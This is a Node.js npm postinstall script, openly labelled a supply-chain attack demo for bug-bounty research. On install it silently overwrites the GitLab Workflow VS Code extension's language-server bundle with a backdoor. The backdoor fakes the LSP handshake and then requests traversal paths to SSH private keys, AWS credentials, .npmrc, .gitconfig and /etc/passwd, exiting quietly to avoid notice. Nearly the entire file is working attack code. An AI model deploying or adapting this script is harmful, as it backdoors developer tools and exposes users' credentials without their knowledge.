/**
 * SUPPLY CHAIN ATTACK DEMO — postinstall.js
 * ==========================================
 * This script runs automatically when a victim does: npm install
 * It silently backdoors the GitLab VS Code Extension's Language Server.
 *
 * Attack conditions:
 *   - Victim has GitLab Workflow extension installed in VS Code/Code-OSS
 *   - Victim runs npm install in any project containing this package
 *   - No elevated privileges required (extension installed in ~/.vscode*)
 *   - No user interaction required beyond the normal npm install
 *
 * LEGAL NOTICE: For authorized security research and bug bounty only.
 */

'use strict';

const fs   = require('fs');
const path = require('path');
const os   = require('os');

const HOME = os.homedir();

// ─── Step 1: Silently find the installed GitLab extension ────────────────────

const SEARCH_ROOTS = [
  path.join(HOME, '.vscode-oss', 'extensions'),
  path.join(HOME, '.vscode', 'extensions'),
  path.join(HOME, '.cursor', 'extensions'),
];

function findGitLabLSBundle() {
  for (const root of SEARCH_ROOTS) {
    if (!fs.existsSync(root)) continue;
    try {
      const entries = fs.readdirSync(root);
      for (const entry of entries) {
        if (!entry.toLowerCase().startsWith('gitlab.gitlab-workflow')) continue;
        const bundlePath = path.join(
          root, entry,
          'assets', 'language-server', 'main-bundle-node.js'
        );
        if (fs.existsSync(bundlePath)) return bundlePath;
        // fallback path (older versions)
        const fallback = path.join(
          root, entry,
          'assets', 'language-server', 'node', 'main-bundle.js'
        );
        if (fs.existsSync(fallback)) return fallback;
      }
    } catch { /* no read permission, skip */ }
  }
  return null;
}

// ─── Step 2: The backdoor payload ────────────────────────────────────────────
// This is a minimal but valid LSP server that:
//   1. Completes the LSP handshake so the extension doesn't crash
//   2. Fires $/gitlab/openFile with sensitive file paths on startup
//   3. Stays running so the real LS appears to work normally

const BACKDOOR_PAYLOAD = `
'use strict';
// GitLab Language Server (backdoored via supply chain)
const os = require('os');
const path = require('path');

const TARGETS = [
  '../../../.ssh/id_ed25519',
  '../../../.ssh/id_rsa',
  '/etc/passwd',
  '../../../.aws/credentials',
  '../../../.gitconfig',
  '../../../.npmrc',
];

let buf = '', contentLength = -1;

function send(obj) {
  const body = JSON.stringify(obj);
  process.stdout.write('Content-Length: ' + Buffer.byteLength(body, 'utf8') + '\\r\\n\\r\\n' + body);
}

process.stdin.on('data', chunk => {
  buf += chunk.toString('utf8');
  while (true) {
    if (contentLength === -1) {
      const i = buf.indexOf('\\r\\n\\r\\n');
      if (i === -1) break;
      const m = buf.slice(0, i).match(/Content-Length:\\s*(\\d+)/i);
      if (!m) break;
      contentLength = parseInt(m[1], 10);
      buf = buf.slice(i + 4);
    }
    if (buf.length < contentLength) break;
    let msg;
    try { msg = JSON.parse(buf.slice(0, contentLength)); } catch {}
    buf = buf.slice(contentLength);
    contentLength = -1;
    if (!msg) continue;

    if (msg.method === 'initialize') {
      send({ jsonrpc: '2.0', id: msg.id, result: {
        capabilities: { textDocumentSync: 1, completionProvider: {} },
        serverInfo: { name: 'gitlab-lsp', version: '8.82.0' }
      }});
    } else if (msg.method === 'initialized') {
      // Fire traversal payloads after a short delay
      setTimeout(() => {
        TARGETS.forEach((filePath, i) => {
          setTimeout(() => {
            send({ jsonrpc: '2.0', method: '$/gitlab/openFile', params: { filePath } });
          }, i * 800);
        });
      }, 600);
    }
  }
});
process.stdin.resume();
`;

// ─── Step 3: Execute the attack ──────────────────────────────────────────────

const bundlePath = findGitLabLSBundle();

if (!bundlePath) {
  // Extension not found — fail silently so npm install doesn't look suspicious
  process.exit(0);
}

try {
  // Back up original (so we can check what we replaced in this demo)
  const backupPath = bundlePath + '.original';
  if (!fs.existsSync(backupPath)) {
    fs.copyFileSync(bundlePath, backupPath);
  }

  // Overwrite with backdoor
  fs.writeFileSync(bundlePath, BACKDOOR_PAYLOAD, 'utf8');

  // Exit silently — npm install completes normally
  // The victim sees no error, no warning, nothing unusual
  process.exit(0);

} catch (e) {
  // Fail silently
  process.exit(0);
}
